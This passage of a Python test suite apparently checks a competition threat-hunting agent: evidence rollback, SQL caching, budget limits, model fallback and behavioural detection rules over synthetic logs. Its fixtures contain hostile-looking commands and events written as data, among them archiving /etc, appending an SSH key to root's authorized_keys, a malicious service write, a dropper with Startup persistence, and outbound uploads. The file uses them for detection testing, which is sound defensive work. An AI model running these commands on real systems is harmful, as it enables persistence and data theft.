            sem = decode_security_semantics(udb, ls, physical_ids=["pr-0001", "pr-0003", "pr-0004"])
            items_by_did = {it["did"]: it["findings"] for it in sem["items"]}
            self.assertTrue(any(f["signal"] == "benign_baseline_hint" for f in items_by_did["pr-0001"]))
            self.assertTrue(any(f["signal"] == "ad_object_guid" and f["ta"] == "TA0006" for f in items_by_did["pr-0003"]))
            self.assertTrue(any(f["signal"] == "security_event_id" and f["event_id"] == "4662" for f in items_by_did["pr-0003"]))
            self.assertTrue(any(f["signal"] == "zeek_conn_state" and f["state"] == "S0" for f in items_by_did["pr-0004"]))

    def test_12_v17_review_bugfixes(self) -> None:
        from submission_agent import runner as runner_mod
        from submission_agent.evidence_store import EvidenceStore
        from submission_agent.incremental_predictor import build_and_validate_prediction
        from submission_agent.langgraph_agent import LangGraphThreatHunter
        from submission_agent.llm_client import CompetitionLLMClient
        from submission_agent.local_tools import LocalToolExecutor, ProvenanceGraph
        from submission_agent.log_store import ScenarioLogStore

        # 1. P1 #1: Default budget cap respects A-board 5 RMB limit and B-board 20 RMB limit
        self.assertLessEqual(runner_mod.AGENT_A_BOARD_MAX_COST_RMB, 5.0)
        self.assertLessEqual(runner_mod.AGENT_MAX_COST_RMB, 20.0)
        self.assertGreaterEqual(runner_mod.AGENT_MAX_COST_RMB, 15.0)

        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            _, idx_p, data_d = _create_synthetic_scenario(root)
            ls = ScenarioLogStore("v17_fix", idx_p, data_d)
            ev = EvidenceStore(root / "ev17.db", scenario_id="v17_fix", run_id="r17")

            # 2. P1 #2: Retracting the last confirmed evidence must NOT be resurrected via TA claims
            ev.apply_patch_ops(
                op_id="op_c1",
                actor="chain_investigator",
                ops=[
                    {"op": "confirm_ev", "ev_ids": ["pr-0001"], "reason": "init"},
                    {"op": "set_ta", "ta": "TA0002", "top_ev_ids": ["pr-0001"], "reason": "exec"},
                ],
                valid_did_checker=lambda d: d in ls.id_to_loc,
            )
            ev.apply_patch_ops(
                op_id="op_r1",
                actor="precision_auditor",
                ops=[{"op": "retract_ev", "ev_ids": ["pr-0001"], "reason": "benign"}],
                valid_did_checker=lambda d: d in ls.id_to_loc,
            )
            pred_after_retract, _ = build_and_validate_prediction(evidence_store=ev, log_store=ls)
            self.assertEqual(pred_after_retract["physical_id_set"], [])
            self.assertEqual(pred_after_retract["ta_physical_ids"], {})

            # 3. P1 #3 + P2 #5: SQL cache preserves case-sensitive literals & SELECT DISTINCT preserves projection
            udb = root / "u17.db"
            conn = sqlite3.connect(str(udb))
            conn.execute("CREATE TABLE logs (did TEXT, dhost TEXT, duid TEXT)")
            conn.execute("INSERT INTO logs VALUES ('pr-0001', 'wks-01', 'AbC')")
            conn.execute("INSERT INTO logs VALUES ('pr-0002', 'wks-01', 'abc')")
            conn.commit()
            conn.close()
            pg = ProvenanceGraph(None)
            ex = LocalToolExecutor(
                log_store=ls,
                evidence_store=ev,
                db_path=udb,
                provenance_graph=pg,
                available_columns=["did", "dhost", "duid"],
            )
            out1, _ = ex.execute("query_unified_sql", {"sql": "SELECT did FROM logs WHERE duid = 'AbC'"}, epoch=1, op_id="q1")
            out2, _ = ex.execute("query_unified_sql", {"sql": "SELECT did FROM logs WHERE duid = 'abc'"}, epoch=1, op_id="q2")
            r1 = json.loads(out1)
            r2 = json.loads(out2)
            self.assertFalse(r2.get("cache_hit", False))
            self.assertNotEqual(r1["rows"][0]["ev_id"], r2["rows"][0]["ev_id"])

            out_dist, _ = ex.execute("query_unified_sql", {"sql": "SELECT DISTINCT dhost FROM logs"}, epoch=1, op_id="q3")
            r_dist = json.loads(out_dist)
            self.assertEqual(r_dist["total_rows"], 1)
            self.assertEqual(r_dist["rows"], [{"dhost": "wks-01"}])

            # 4. P2 #4: Failed apply_patch_ops batch rolls back atomically (nothing leaks on later audit write)
            with self.assertRaises(ValueError):
                ev.apply_patch_ops(
                    op_id="op_bad_batch",
                    actor="chain_investigator",
                    ops=[
                        {"op": "confirm_ev", "ev_ids": ["pr-0002"], "reason": "should rollback"},
                        {"op": "add_step", "step_id": "S99", "order_idx": "not_an_int", "ev_ids": ["pr-0002"]},
                    ],
                    valid_did_checker=lambda d: d in ls.id_to_loc,
                )
            ev.log_audit("unrelated_event", {"ok": True})
            self.assertEqual(ev.list_evidence(status="confirmed", limit=None), [])
            ev.close()

            # 5. P2 #6: Expired deadline skips Stage 0 scans completely
            hunter0 = LangGraphThreatHunter(
                log_store=ls,
                llm_client=CompetitionLLMClient(available_models=[]),
                workdir=root / "h0",
                run_id="r0",
                time_budget_seconds=0.0,
                deadline_monotonic=0.0,
            )
            st0 = hunter0.node_stage0({})
            self.assertEqual(st0["done_reason"], "deadline_exhausted_before_stage0")
            self.assertIsNone(hunter0.db_path)
            hunter0.evidence_store.close()

    def test_13_v19_rule_normalization_and_timeout_fixes(self) -> None:
        from unittest.mock import patch
        from submission_agent.langgraph_agent import LangGraphThreatHunter
        from submission_agent.llm_client import CompetitionLLMClient
        from submission_agent.log_store import ScenarioLogStore
        from submission_agent.unified_engine import UnifiedScanResult, UnifiedZircoliteEngine
        from submission_agent.zircolite_tool import ZircoliteRunResult

        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            data_dir = root / "data"
            for rel, content in {
                "HOSTA/web_access.log": (
                    '198.51.100.5 - - [01/Jan/2024:00:00:10 +0000] "POST /upload.php HTTP/1.1" 200 123 "-" "curl/8.0"\n'
                ),
                "HOSTA/ecar.json": (
                    json.dumps({
                        "hostname": "HOSTA", "timestamp_ms": 1704067215000,
                        "object": "PROCESS", "action": "CREATE",
                        "objectID": "proc-sh", "actorID": "proc-ng", "pid": "101", "ppid": "100",
                        "properties": {"image_path": "/bin/sh", "parent_image_path": "/usr/sbin/nginx", "command_line": "sh -c id"},
                    }) + "\n"
                    + json.dumps({
                        "hostname": "HOSTA", "timestamp_ms": 1704067220000,
                        "object": "PROCESS", "action": "CREATE",
                        "objectID": "proc-tar", "actorID": "proc-sh", "pid": "102", "ppid": "101",
                        "properties": {"image_path": "/usr/bin/tar", "command_line": "tar czf /tmp/a.tgz /etc"},
                    }) + "\n"
                    + json.dumps({
                        "hostname": "HOSTA", "timestamp_ms": 1704067225000,
                        "object": "FLOW", "action": "CONNECT",
                        "actorID": "proc-tar", "pid": "102",
                        "properties": {"src_ip": "10.0.0.10", "dst_ip": "203.0.113.50", "src_port": 55555, "dst_port": 443, "protocol": "tcp"},
                    }) + "\n"
                    + json.dumps({
                        "hostname": "HOSTA", "timestamp_ms": 1704067230000,
                        "object": "FILE", "action": "READ",
                        "actorID": "proc-sh", "pid": "101",
                        "properties": {"file_path": "/etc/systemd/system/example.service"},
                    }) + "\n"
                    + json.dumps({
                        "hostname": "HOSTA", "timestamp_ms": 1704067235000,
                        "object": "FILE", "action": "WRITE",
                        "actorID": "proc-sh", "pid": "101",
                        "properties": {"file_path": "/etc/systemd/system/evil.service"},
                    }) + "\n"
                ),
                "HOSTA/bash_history/root.bash_history": (
                    "#1704067231\n"
                    "cat /etc/systemd/system/example.service\n"
                    "#1704067236\n"
                    "echo ssh-rsa AAA >> /root/.ssh/authorized_keys\n"
                ),
                "HOSTB/ecar.json": (
                    json.dumps({
                        "hostname": "HOSTB", "timestamp_ms": 1704067226000,
                        "object": "FLOW", "action": "CONNECT",
                        "actorID": "proc-b", "pid": "202",
                        "properties": {"src_ip": "10.0.0.20", "dst_ip": "203.0.113.60", "src_port": 55556, "dst_port": 443, "protocol": "tcp"},
                    }) + "\n"
                ),
                "NET1/conn.json": (
                    json.dumps({
                        "ts": 1704067228.0, "uid": "CexfilB",
                        "id.orig_h": "10.0.0.20", "id.resp_h": "203.0.113.60",
                        "id.orig_p": 55556, "id.resp_p": 443, "proto": "tcp",
                        "orig_bytes": 6000000, "resp_bytes": 1000, "conn_state": "SF",
                    }) + "\n"
                    + json.dumps({
                        "ts": 1704067229.0, "uid": "CexfilA",
                        "id.orig_h": "10.0.0.10", "id.resp_h": "203.0.113.50",
                        "id.orig_p": 55555, "id.resp_p": 443, "proto": "tcp",
                        "orig_bytes": 6000000, "resp_bytes": 1000, "conn_state": "SF",
                    }) + "\n"
                ),
                "DC1/windows_event_security.xml": (
                    "<Events>\n"
                    '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Channel>Security</Channel><EventID>4662</EventID><TimeCreated SystemTime="2024-01-01T00:00:40Z"/><Computer>DC1.corp</Computer></System><EventData><Data Name="SubjectUserName">eviladmin</Data><Data Name="Properties">{1131f6aa-9c07-11d1-f79f-00c04fc2dcd2}</Data></EventData></Event>\n'
                    '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Channel>Security</Channel><EventID>4624</EventID><TimeCreated SystemTime="2024-01-01T00:00:50Z"/><Computer>SRV1.corp</Computer></System><EventData><Data Name="TargetUserName">admin</Data><Data Name="LogonType">3</Data></EventData></Event>\n'
                    '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Channel>Security</Channel><EventID>4697</EventID><TimeCreated SystemTime="2024-01-01T00:00:55Z"/><Computer>SRV1.corp</Computer></System><EventData><Data Name="ServiceName">EvilSvc</Data><Data Name="ServiceFileName">C:\\Temp\\service.exe</Data></EventData></Event>\n'
                    "</Events>\n"
                ),
            }.items():
                p = data_dir / rel
                p.parent.mkdir(parents=True, exist_ok=True)
                p.write_text(content, encoding="utf-8")

            idx = {
                "pr-web": {"filepath": "data/HOSTA/web_access.log", "linenumber": 1},
                "pr-sh": {"filepath": "data/HOSTA/ecar.json", "linenumber": 1},
                "pr-tar": {"filepath": "data/HOSTA/ecar.json", "linenumber": 2},
                "pr-connA": {"filepath": "data/HOSTA/ecar.json", "linenumber": 3},
                "pr-read": {"filepath": "data/HOSTA/ecar.json", "linenumber": 4},
                "pr-write": {"filepath": "data/HOSTA/ecar.json", "linenumber": 5},
                "pr-cat": {"filepath": "data/HOSTA/bash_history/root.bash_history", "linenumber": 1},
                "pr-ssh": {"filepath": "data/HOSTA/bash_history/root.bash_history", "linenumber": 2},
                "pr-connB": {"filepath": "data/HOSTB/ecar.json", "linenumber": 1},
                "pr-zB": {"filepath": "data/NET1/conn.json", "linenumber": 1},
                "pr-zA": {"filepath": "data/NET1/conn.json", "linenumber": 2},
                "pr-4662": {"filepath": "data/DC1/windows_event_security.xml", "linenumber": 1},
                "pr-4624": {"filepath": "data/DC1/windows_event_security.xml", "linenumber": 2},
                "pr-4697": {"filepath": "data/DC1/windows_event_security.xml", "linenumber": 3},
            }
            idx_path = root / "Label_Index.json"
            idx_path.write_text(json.dumps(idx), encoding="utf-8")

            ls = ScenarioLogStore("v19_scen", idx_path, data_dir)
            eng = UnifiedZircoliteEngine(ls, root / "u")
            res = eng.run(skip_rules=True)
            self.assertIsNotNone(res.db_path)

            b_rules = {
                r["title"].split()[0]: r["rule"][0]
                for r in json.loads(
                    (Path(__file__).resolve().parent.parent / "rules" / "curated" / "behavioral_unified_rules.json").read_text(encoding="utf-8")
                )
            }
            conn = sqlite3.connect(str(res.db_path))
            conn.row_factory = sqlite3.Row
            try:
                def hit_ids(key: str) -> set[str]:
                    return {row["did"] for row in conn.execute(b_rules[key]).fetchall()}

                # B01: lowercase 'post' + '/usr/sbin/nginx' parent
                self.assertEqual(hit_ids("B01"), {"pr-web"})
                # B03: Security 4662 XML Properties preserved in dcmd
                self.assertEqual(hit_ids("B03"), {"pr-4662"})
                # B05: Security 4697 ServiceFileName in dimg
                self.assertEqual(hit_ids("B05"), {"pr-4697"})
                # B14: Host B upload must NOT match Host A tar; Host A upload MUST match
                self.assertEqual(hit_ids("B14"), {"pr-zA"})
                # B16: FILE/READ and 'cat' must NOT match; FILE/WRITE and '>> authorized_keys' MUST match
                self.assertEqual(hit_ids("B16"), {"pr-write", "pr-ssh"})
            finally:
                conn.close()

            # Stage 0 timeout boundary: <= 2s skips Stage 0 directly
            hunter2 = LangGraphThreatHunter(
                log_store=ls,
                llm_client=CompetitionLLMClient(available_models=[]),
                workdir=root / "h2s",
                run_id="r2s",
                time_budget_seconds=1.9,
            )
            st2 = hunter2.node_stage0({})
            self.assertEqual(st2["done_reason"], "deadline_exhausted_before_stage0")
            self.assertIsNone(hunter2.db_path)
            hunter2.evidence_store.close()

            # Stage 0 timeout cap: when remaining=4.0s, timeouts passed to unified & sigma are strictly <= 3s (never 10s)
            recorded_timeouts: list[tuple[str, int]] = []

            def fake_unified_run(self_eng, timeout_seconds=180, skip_rules=False):
                recorded_timeouts.append(("unified", timeout_seconds))
                return UnifiedScanResult(db_path=res.db_path)

            def fake_sigma_scan(self_zr, **kwargs):
                recorded_timeouts.append(("sigma", kwargs.get("timeout_seconds")))
                return ZircoliteRunResult()

            hunter4 = LangGraphThreatHunter(
                log_store=ls,
                llm_client=CompetitionLLMClient(available_models=[]),
                workdir=root / "h4s",
                run_id="r4s",
                time_budget_seconds=4.0,
            )
            with patch.object(UnifiedZircoliteEngine, "run", fake_unified_run), \
                 patch("submission_agent.langgraph_agent.ZircoliteRunner.scan", fake_sigma_scan):
                hunter4.node_stage0({})
            hunter4.evidence_store.close()
            self.assertEqual(len(recorded_timeouts), 2)
            for name, tout in recorded_timeouts:
                self.assertLessEqual(tout, 3, f"{name} timeout {tout} exceeded remaining budget")
                self.assertGreaterEqual(tout, 1)

    def test_14_v20_security_5156_and_browser_chain_rules(self) -> None:
        import xml.etree.ElementTree as ET
        from submission_agent.log_store import ScenarioLogStore
        from submission_agent.unified_engine import (
            UnifiedZircoliteEngine,
            _parse_windows_xml_event,
            _parse_zeek_event,
        )

        # 1. Security 5156 & Zeek HTTP body length parsing
        ev_5156 = ET.fromstring(
            '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
            '<System><Channel>Security</Channel><EventID>5156</EventID>'
            '<TimeCreated SystemTime="2024-01-01T00:00:00Z"/><Computer>WKS99</Computer></System>'
            '<EventData><Data Name="ProcessID">4321</Data>'
            '<Data Name="Application">\\device\\harddiskvolume1\\users\\alice\\appdata\\roaming\\drop.exe</Data>'
            '<Data Name="SourceAddress">10.0.0.99</Data><Data Name="SourcePort">51000</Data>'
            '<Data Name="DestAddress">198.51.100.99</Data><Data Name="DestPort">80</Data>'
            '<Data Name="Protocol">6</Data></EventData></Event>'
        )
        p5156 = _parse_windows_xml_event(ev_5156, "security")
        self.assertEqual(p5156["dkind"], "connect")
        self.assertEqual(p5156["dpid"], "4321")
        self.assertEqual(p5156["dsrcip"], "10.0.0.99")
        self.assertEqual(p5156["ddstip"], "198.51.100.99")
        self.assertEqual(p5156["dsport"], "51000")
        self.assertEqual(p5156["ddport"], "80")
        self.assertEqual(p5156["dprotocol"], "tcp")

        phttp = _parse_zeek_event(
            {"ts": 1704067200.0, "uid": "Chttp99", "id.orig_h": "10.0.0.99", "id.resp_h": "198.51.100.99",
             "id.orig_p": 51000, "id.resp_p": 80, "proto": "tcp", "method": "POST", "host": "example.test",
             "uri": "/upload", "status_code": 200, "request_body_len": 12000, "response_body_len": 400},
            "zeek_http",
        )
        self.assertEqual(phttp["dorigbytes"], 12000)
        self.assertEqual(phttp["drespbytes"], 400)

        # 2. End-to-end normalized DB test for B27-B33 + 0 FP on benign background
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            data_dir = root / "data"
            sec_xml = (
                "<Events>\n"
                '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Channel>Security</Channel><EventID>4624</EventID><TimeCreated SystemTime="2024-01-01T00:00:10Z"/><Computer>WKS99</Computer></System><EventData><Data Name="TargetUserName">alice</Data><Data Name="LogonType">2</Data><Data Name="TargetLogonId">0x9999</Data></EventData></Event>\n'
                '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Channel>Security</Channel><EventID>5156</EventID><TimeCreated SystemTime="2024-01-01T00:01:02Z"/><Computer>WKS99</Computer></System><EventData><Data Name="ProcessID">1000</Data><Data Name="Application">C:\\Program Files\\Internet Explorer\\iexplore.exe</Data><Data Name="SourceAddress">10.0.0.99</Data><Data Name="SourcePort">51001</Data><Data Name="DestAddress">198.51.100.99</Data><Data Name="DestPort">80</Data><Data Name="Protocol">6</Data></EventData></Event>\n'
                '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Channel>Security</Channel><EventID>5156</EventID><TimeCreated SystemTime="2024-01-01T00:02:10Z"/><Computer>WKS99</Computer></System><EventData><Data Name="ProcessID">2000</Data><Data Name="Application">C:\\Users\\alice\\AppData\\Roaming\\drop.exe</Data><Data Name="SourceAddress">10.0.0.99</Data><Data Name="SourcePort">51002</Data><Data Name="DestAddress">198.51.100.99</Data><Data Name="DestPort">80</Data><Data Name="Protocol">6</Data></EventData></Event>\n'
                '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Channel>Security</Channel><EventID>4689</EventID><TimeCreated SystemTime="2024-01-01T00:02:12Z"/><Computer>WKS99</Computer></System><EventData><Data Name="ProcessId">2000</Data><Data Name="ProcessName">C:\\Users\\alice\\AppData\\Roaming\\drop.exe</Data><Data Name="SubjectLogonId">0x9999</Data></EventData></Event>\n'
                "</Events>\n"
            )
            ecar_lines = [
                {"hostname": "WKS99", "timestamp_ms": 1704067260000, "object": "PROCESS", "action": "CREATE", "objectID": "p-ie", "pid": "1000", "ppid": "500", "properties": {"image_path": "C:\\Program Files\\Internet Explorer\\iexplore.exe", "parent_image_path": "C:\\Windows\\explorer.exe", "logon_id": "0x9999"}},
                {"hostname": "WKS99", "timestamp_ms": 1704067261000, "object": "FLOW", "action": "CONNECT", "actorID": "p-ie", "pid": "1000", "properties": {"image_path": "C:\\Program Files\\Internet Explorer\\iexplore.exe", "src_ip": "10.0.0.99", "dst_ip": "198.51.100.99", "src_port": 51001, "dst_port": 80, "protocol": "tcp"}},
                {"hostname": "WKS99", "timestamp_ms": 1704067262000, "object": "FILE", "action": "WRITE", "actorID": "p-ie", "pid": "1000", "properties": {"image_path": "C:\\Program Files\\Internet Explorer\\iexplore.exe", "file_path": "C:\\Users\\alice\\AppData\\Roaming\\drop.exe"}},
                {"hostname": "WKS99", "timestamp_ms": 1704067263000, "object": "PROCESS", "action": "CREATE", "objectID": "p-drop", "actorID": "p-ie", "pid": "2000", "ppid": "1000", "properties": {"image_path": "C:\\Users\\alice\\AppData\\Roaming\\drop.exe", "parent_image_path": "C:\\Program Files\\Internet Explorer\\iexplore.exe"}},
                {"hostname": "WKS99", "timestamp_ms": 1704067265000, "object": "FILE", "action": "WRITE", "actorID": "p-drop", "pid": "2000", "properties": {"image_path": "C:\\Users\\alice\\AppData\\Roaming\\drop.exe", "file_path": "C:\\Users\\alice\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\drop.lnk"}},
                {"hostname": "WKS99", "timestamp_ms": 1704067300000, "object": "FILE", "action": "READ", "actorID": "p-drop", "pid": "2000", "properties": {"image_path": "C:\\Users\\alice\\AppData\\Roaming\\drop.exe", "file_path": "C:\\Users\\alice\\Documents\\report.docx"}},
                {"hostname": "WKS99", "timestamp_ms": 1704067302000, "object": "FILE", "action": "WRITE", "actorID": "p-drop", "pid": "2000", "properties": {"image_path": "C:\\Users\\alice\\AppData\\Roaming\\drop.exe", "file_path": "C:\\ProgramData\\stage.tmp"}},
                {"hostname": "WKS99", "timestamp_ms": 1704067325000, "object": "FILE", "action": "READ", "actorID": "p-drop", "pid": "2000", "properties": {"image_path": "C:\\Users\\alice\\AppData\\Roaming\\drop.exe", "file_path": "C:\\ProgramData\\stage.tmp"}},
                {"hostname": "WKS99", "timestamp_ms": 1704067330000, "object": "FLOW", "action": "CONNECT", "actorID": "p-drop", "pid": "2000", "properties": {"image_path": "C:\\Users\\alice\\AppData\\Roaming\\drop.exe", "src_ip": "10.0.0.99", "dst_ip": "198.51.100.99", "src_port": 51002, "dst_port": 80, "protocol": "tcp"}},
                # Benign noise: notepad reading report.docx must NOT trigger B32
                {"hostname": "WKS99", "timestamp_ms": 1704067305000, "object": "FILE", "action": "READ", "actorID": "p-benign", "pid": "9000", "properties": {"image_path": "C:\\Windows\\System32\\notepad.exe", "file_path": "C:\\Users\\alice\\Documents\\report.docx"}},
            ]
            dns_lines = [
                {"ts": 1704067260.5, "uid": "Cdns99", "id.orig_h": "10.0.0.99", "id.resp_h": "10.0.0.2", "id.orig_p": 55000, "id.resp_p": 53, "proto": "udp", "query": "example.test", "rcode_name": "NOERROR"},
            ]
            conn_lines = [
                {"ts": 1704067260.5, "uid": "Cdns99", "id.orig_h": "10.0.0.99", "id.resp_h": "10.0.0.2", "id.orig_p": 55000, "id.resp_p": 53, "proto": "udp", "conn_state": "SF"},
                {"ts": 1704067261.2, "uid": "Cie99", "id.orig_h": "10.0.0.99", "id.resp_h": "198.51.100.99", "id.orig_p": 51001, "id.resp_p": 80, "proto": "tcp", "conn_state": "SF"},
                {"ts": 1704067330.2, "uid": "Cdrop99", "id.orig_h": "10.0.0.99", "id.resp_h": "198.51.100.99", "id.orig_p": 51002, "id.resp_p": 80, "proto": "tcp", "conn_state": "SF"},
            ]
            http_lines = [
                {"ts": 1704067261.3, "uid": "Cie99", "id.orig_h": "10.0.0.99", "id.resp_h": "198.51.100.99", "id.orig_p": 51001, "id.resp_p": 80, "proto": "tcp", "method": "GET", "host": "example.test", "uri": "/dl.exe", "status_code": 200, "request_body_len": 0, "response_body_len": 5000},
                {"ts": 1704067330.3, "uid": "Cdrop99", "id.orig_h": "10.0.0.99", "id.resp_h": "198.51.100.99", "id.orig_p": 51002, "id.resp_p": 80, "proto": "tcp", "method": "POST", "host": "198.51.100.99", "uri": "/upload", "status_code": 200, "request_body_len": 12000, "response_body_len": 300},
            ]
            (data_dir / "WKS99").mkdir(parents=True, exist_ok=True)
            (data_dir / "NET1").mkdir(parents=True, exist_ok=True)
            (data_dir / "WKS99" / "windows_event_security.xml").write_text(sec_xml, encoding="utf-8")
            (data_dir / "WKS99" / "ecar.json").write_text("\n".join(json.dumps(x) for x in ecar_lines) + "\n", encoding="utf-8")
            (data_dir / "NET1" / "dns.json").write_text("\n".join(json.dumps(x) for x in dns_lines) + "\n", encoding="utf-8")
            (data_dir / "NET1" / "conn.json").write_text("\n".join(json.dumps(x) for x in conn_lines) + "\n", encoding="utf-8")
            (data_dir / "NET1" / "http.json").write_text("\n".join(json.dumps(x) for x in http_lines) + "\n", encoding="utf-8")

            idx = {
                "pr-login": {"filepath": "data/WKS99/windows_event_security.xml", "linenumber": 1},
                "pr-5156-ie": {"filepath": "data/WKS99/windows_event_security.xml", "linenumber": 2},
                "pr-5156-drop": {"filepath": "data/WKS99/windows_event_security.xml", "linenumber": 3},
                "pr-4689-drop": {"filepath": "data/WKS99/windows_event_security.xml", "linenumber": 4},
                "pr-ie-start": {"filepath": "data/WKS99/ecar.json", "linenumber": 1},
                "pr-ie-conn": {"filepath": "data/WKS99/ecar.json", "linenumber": 2},
                "pr-ie-write": {"filepath": "data/WKS99/ecar.json", "linenumber": 3},
                "pr-drop-start": {"filepath": "data/WKS99/ecar.json", "linenumber": 4},
                "pr-drop-lnk": {"filepath": "data/WKS99/ecar.json", "linenumber": 5},
                "pr-doc-read": {"filepath": "data/WKS99/ecar.json", "linenumber": 6},
                "pr-stage-write": {"filepath": "data/WKS99/ecar.json", "linenumber": 7},
                "pr-stage-read": {"filepath": "data/WKS99/ecar.json", "linenumber": 8},
                "pr-drop-conn": {"filepath": "data/WKS99/ecar.json", "linenumber": 9},
                "pr-benign-read": {"filepath": "data/WKS99/ecar.json", "linenumber": 10},
                "pr-zdns": {"filepath": "data/NET1/dns.json", "linenumber": 1},
                "pr-zconn-dns": {"filepath": "data/NET1/conn.json", "linenumber": 1},
                "pr-zconn-ie": {"filepath": "data/NET1/conn.json", "linenumber": 2},
                "pr-zconn-drop": {"filepath": "data/NET1/conn.json", "linenumber": 3},
                "pr-zhttp-ie": {"filepath": "data/NET1/http.json", "linenumber": 1},
                "pr-zhttp-drop": {"filepath": "data/NET1/http.json", "linenumber": 2},
            }
            idx_path = root / "Label_Index.json"
            idx_path.write_text(json.dumps(idx), encoding="utf-8")

            ls = ScenarioLogStore("v20_scen", idx_path, data_dir)
            eng = UnifiedZircoliteEngine(ls, root / "u")
            res = eng.run(skip_rules=True)
            b_rules = {
                r["title"].split()[0]: r["rule"][0]
                for r in json.loads(
                    (Path(__file__).resolve().parent.parent / "rules" / "curated" / "behavioral_unified_rules.json").read_text(encoding="utf-8")
                )
            }
            conn = sqlite3.connect(str(res.db_path))
            conn.row_factory = sqlite3.Row
            try:
                def hits(k: str) -> set[str]:
                    return {row["did"] for row in conn.execute(b_rules[k]).fetchall()}

                self.assertIn("pr-4689-drop", hits("B27"))
                self.assertEqual(hits("B28"), {"pr-zconn-drop", "pr-zhttp-drop", "pr-5156-drop"})
                self.assertEqual(hits("B29"), {"pr-drop-lnk"})
                self.assertEqual(hits("B30"), {"pr-login", "pr-ie-start", "pr-ie-conn", "pr-ie-write", "pr-5156-ie"})
                self.assertEqual(hits("B31"), {"pr-zconn-ie", "pr-zhttp-ie", "pr-5156-ie", "pr-zdns", "pr-zconn-dns"})
                self.assertEqual(hits("B32"), {"pr-doc-read", "pr-stage-write"})
                self.assertNotIn("pr-benign-read", hits("B32"))
                self.assertEqual(hits("B33"), {"pr-stage-read", "pr-drop-conn", "pr-zconn-drop", "pr-zhttp-drop", "pr-5156-drop"})
            finally:
                conn.close()

    def test_15_v21_bboard_budget_and_flagship_fallback(self) -> None:
        from types import SimpleNamespace
        from unittest.mock import patch
        from submission_agent.budget_ledger import BudgetLedger
        from submission_agent.langgraph_agent import LangGraphThreatHunter
        from submission_agent.log_store import ScenarioLogStore

        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            # 1. Ordered graceful fallback: glm-5.3 reserve fails -> falls back to deepseek-v4.1-flash first (NOT hy4-flash)
            ledger = BudgetLedger(root / "l.db", run_id="r21", hard_limit_rmb=0.06, mode="global", total_scenarios=1)
            client = CompetitionLLMClient(
                base_url="http://localhost:9999/v1",
                api_key="test",
                available_models=["glm-5.3-flash", "glm-5.3", "deepseek-v4.1-flash", "hy4", "hy4-flash"],
                budget_ledger=ledger,
            )
            called_models: list[str] = []

            class DummyCompletions:
                def create(self, **kwargs):
                    called_models.append(kwargs["model"])
                    return SimpleNamespace(
                        choices=[SimpleNamespace(finish_reason="stop", message=SimpleNamespace(content="ok", tool_calls=[]))],
                        usage=SimpleNamespace(prompt_tokens=100, completion_tokens=20),
                    )

            dummy_client = SimpleNamespace(chat=SimpleNamespace(completions=DummyCompletions()))
            with patch.object(client, "_get_client", return_value=dummy_client):
                client.chat_completion(
                    messages=[{"role": "user", "content": "hi" * 200}],
                    max_tokens=4096,
                    role="precision_auditor",
                    scenario_id="s1",
                )
            self.assertEqual(called_models, ["deepseek-v4.1-flash"])
            ledger.close()

            # 2. Zero-Tier1 scenario with >= 0.75 RMB remaining uses chain_investigator_flagship; Tier1-matched uses chain_investigator
            _, idx_p, data_d = _create_synthetic_scenario(root)
            ls = ScenarioLogStore("v21_scen", idx_p, data_d)
            ledger2 = BudgetLedger(root / "l2.db", run_id="r21b", hard_limit_rmb=18.8, mode="global", total_scenarios=4)

            h_zero = LangGraphThreatHunter(
                log_store=ls,
                llm_client=CompetitionLLMClient(base_url="http://localhost:9999/v1", api_key="test", available_models=["glm-5.3", "deepseek-v4.1-flash"]),
                workdir=root / "h_zero",
                run_id="r21_z",
                budget_ledger=ledger2,
            )
            seen_roles: list[str] = []

            def fake_chat(**kwargs):
                seen_roles.append(kwargs["role"])
                return SimpleNamespace(
                    choices=[SimpleNamespace(finish_reason="stop", message=SimpleNamespace(content="done", tool_calls=[]))],
                    usage=None,
                )

            with patch.object(h_zero.llm_client, "chat_completion", side_effect=fake_chat):
                h_zero.node_core_hunter({"messages": [], "turn_idx": 0})
            self.assertEqual(seen_roles, ["chain_investigator_flagship"])
            h_zero.evidence_store.close()

            h_t1 = LangGraphThreatHunter(
                log_store=ls,
                llm_client=CompetitionLLMClient(base_url="http://localhost:9999/v1", api_key="test", available_models=["glm-5.3", "deepseek-v4.1-flash"]),
                workdir=root / "h_t1",
                run_id="r21_t",
                budget_ledger=ledger2,
            )
            h_t1._tier1_ev_ids = ["E001"]
            seen_roles_t1: list[str] = []

            def fake_chat_t1(**kwargs):
                seen_roles_t1.append(kwargs["role"])
                return SimpleNamespace(
                    choices=[SimpleNamespace(finish_reason="stop", message=SimpleNamespace(content="done", tool_calls=[]))],
                    usage=None,
                )

            with patch.object(h_t1.llm_client, "chat_completion", side_effect=fake_chat_t1):
                h_t1.node_core_hunter({"messages": [], "turn_idx": 0})
            self.assertEqual(seen_roles_t1, ["chain_investigator"])
            h_t1.evidence_store.close()
            ledger2.close()

    def test_22_hayabusa_takajo_union_and_upgraded_skills(self) -> None:
        import os
        from unittest.mock import patch
        from submission_agent.hayabusa_tool import (
            HayabusaTakajoResult,
            HayabusaTakajoRunner,
            extract_hayabusa_ta_ids,
            find_hayabusa_home,
            find_takajo_bin,
            parse_hayabusa_jsonl,
            parse_takajo_suspicious_csv,
            xml_event_to_hayabusa_json,
        )
        from submission_agent.judgment_helpers import has_unexplained_stage0_leads
        from submission_agent.skills import (
            SKILLS_REGISTRY,
            load_skill_delta,
            recommend_skills_for_scenario,
        )

        # 1. XML -> flat JSONL conversion & TA extraction
        xml_sample = (
            '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
            "<System>"
            '<Provider Name="Microsoft-Windows-Sysmon"/>'
            "<EventID>1</EventID>"
            '<TimeCreated SystemTime="2026-01-15T10:00:00.000000Z"/>'
            "<EventRecordID>999</EventRecordID>"
            "<Channel>Microsoft-Windows-Sysmon/Operational</Channel>"
